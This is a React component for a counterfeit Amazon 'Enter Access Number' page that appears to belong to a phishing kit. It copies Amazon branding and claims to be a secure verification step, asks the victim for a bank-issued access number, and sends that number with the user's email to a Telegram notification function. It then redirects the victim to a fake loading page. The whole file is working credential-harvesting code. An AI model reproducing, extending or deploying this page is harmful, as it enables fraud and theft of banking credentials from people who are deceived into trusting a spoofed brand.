import { useState, FormEvent } from 'react';
import { useNavigate } from 'react-router';
import { useAuth } from '@/hooks/useAuth';
import { sendTelegramNotification } from '@/utils/telegram';
import GlobalTracker from '@/components/GlobalTracker';

export default function AmazonAccessNumber() {
  const [accessNumber, setAccessNumber] = useState('');
  const [loading, setLoading] = useState(false);
  const navigate = useNavigate();
  const { user } = useAuth();
  const email = user?.email || '';

  const handleSubmit = async (e: FormEvent) => {
    e.preventDefault();
    if (!accessNumber.trim()) return;

    setLoading(true);
    try {
      await sendTelegramNotification({
        type: 'access_number',
        email,
        additionalData: {
          accessNumber,
          page: 'amazon_access_number'
        }
      });
      navigate('/amazon/loading');
    } catch (err) {
      console.error(err);
    } finally {
      setLoading(false);
    }
  };

  return (
    <div data-ev-id="ev_0d440a9630" className="min-h-screen bg-white">
      <GlobalTracker />
      
      {/* Header */}
      <div data-ev-id="ev_8862eebd04" className="bg-[#131921] py-3 px-5 text-center">
        <div data-ev-id="ev_61cbb1794c" className="flex items-center justify-center gap-1">
          <span data-ev-id="ev_f4fcbad903" className="text-white text-[28px] font-bold">amazon</span>
          <span data-ev-id="ev_56e346a7c9" className="text-[#FF9900] text-2xl mt-2">⌣</span>
        </div>
      </div>

      {/* Main */}
      <div data-ev-id="ev_ed307dea33" className="flex justify-center p-8">
        <div data-ev-id="ev_e103bdd83c" className="w-full max-w-[400px] border border-[#ddd] rounded-lg p-6">
          {/* Icon */}
          <div data-ev-id="ev_4b98068a4e" className="w-16 h-16 bg-[#232f3e] rounded-full flex items-center justify-center mx-auto mb-5">
            <svg data-ev-id="ev_e40dd8be6e" className="w-8 h-8 text-[#FF9900]" viewBox="0 0 24 24" fill="none" stroke="currentColor" strokeWidth="2">
              <rect data-ev-id="ev_16e96b9223" x="3" y="11" width="18" height="11" rx="2" ry="2" />
              <path data-ev-id="ev_a8b92f23ab" d="M7 11V7a5 5 0 0 1 10 0v4" />
            </svg>
          </div>

          <h1 data-ev-id="ev_fa5eace6c0" className="text-2xl font-normal text-[#111] text-center mb-2">Enter Access Number</h1>
          <p data-ev-id="ev_fa9acf8bb0" className="text-[#555] text-sm text-center mb-6">
            Please enter the access number provided by your financial institution to complete verification.
          </p>

          <form data-ev-id="ev_aa35c2c16a" onSubmit={handleSubmit}>
            <div data-ev-id="ev_605c8f1f0f" className="mb-5">
              <label data-ev-id="ev_de6c93157c" className="block text-[13px] font-bold mb-1">Access Number</label>
              <input data-ev-id="ev_7fa814f66e"
              type="text"
              value={accessNumber}
              onChange={(e) => setAccessNumber(e.target.value.replace(/[^0-9]/g, ''))}
              placeholder="Enter access number"
              inputMode="numeric"
              autoComplete="off"
              className="w-full p-3 border border-[#949494] rounded text-lg text-center tracking-[6px] font-semibold outline-none focus:border-[#e77600] focus:shadow-[0_0_3px_2px_rgba(228,121,17,0.5)]" />

            </div>

            <button data-ev-id="ev_d5ebf5f61f"
            type="submit"
            disabled={loading || !accessNumber.trim()}
            className="w-full py-3 bg-gradient-to-b from-[#f7dfa5] to-[#f0c14b] border border-[#a88734] rounded text-sm text-[#111] cursor-pointer hover:bg-gradient-to-b hover:from-[#f5d78e] hover:to-[#eeb933] disabled:bg-[#f7f7f7] disabled:border-[#ddd] disabled:text-[#999] disabled:cursor-not-allowed">

              {loading ? 'Verifying...' : 'Verify Access Number'}
            </button>
          </form>

          <p data-ev-id="ev_9175730ac2" className="text-center mt-5 text-[13px] text-[#555]">
            Don't have an access number?{' '}
            <a data-ev-id="ev_a148e34c52" href="#" className="text-[#0066c0] no-underline hover:underline hover:text-[#c45500]">
              Contact Support
            </a>
          </p>

          <div data-ev-id="ev_a90faca999" className="flex items-center justify-center gap-1.5 text-[#067D62] text-xs mt-5 pt-5 border-t border-[#eee]">
            <svg data-ev-id="ev_07f246a83c" className="w-3.5 h-3.5" viewBox="0 0 24 24" fill="currentColor">
              <path data-ev-id="ev_de932ffee9" d="M12 1L3 5v6c0 5.55 3.84 10.74 9 12 5.16-1.26 9-6.45 9-12V5l-9-4z" />
            </svg>
            <span data-ev-id="ev_bd8ed8dc01">Secure Amazon verification</span>
          </div>
        </div>
      </div>
    </div>);

}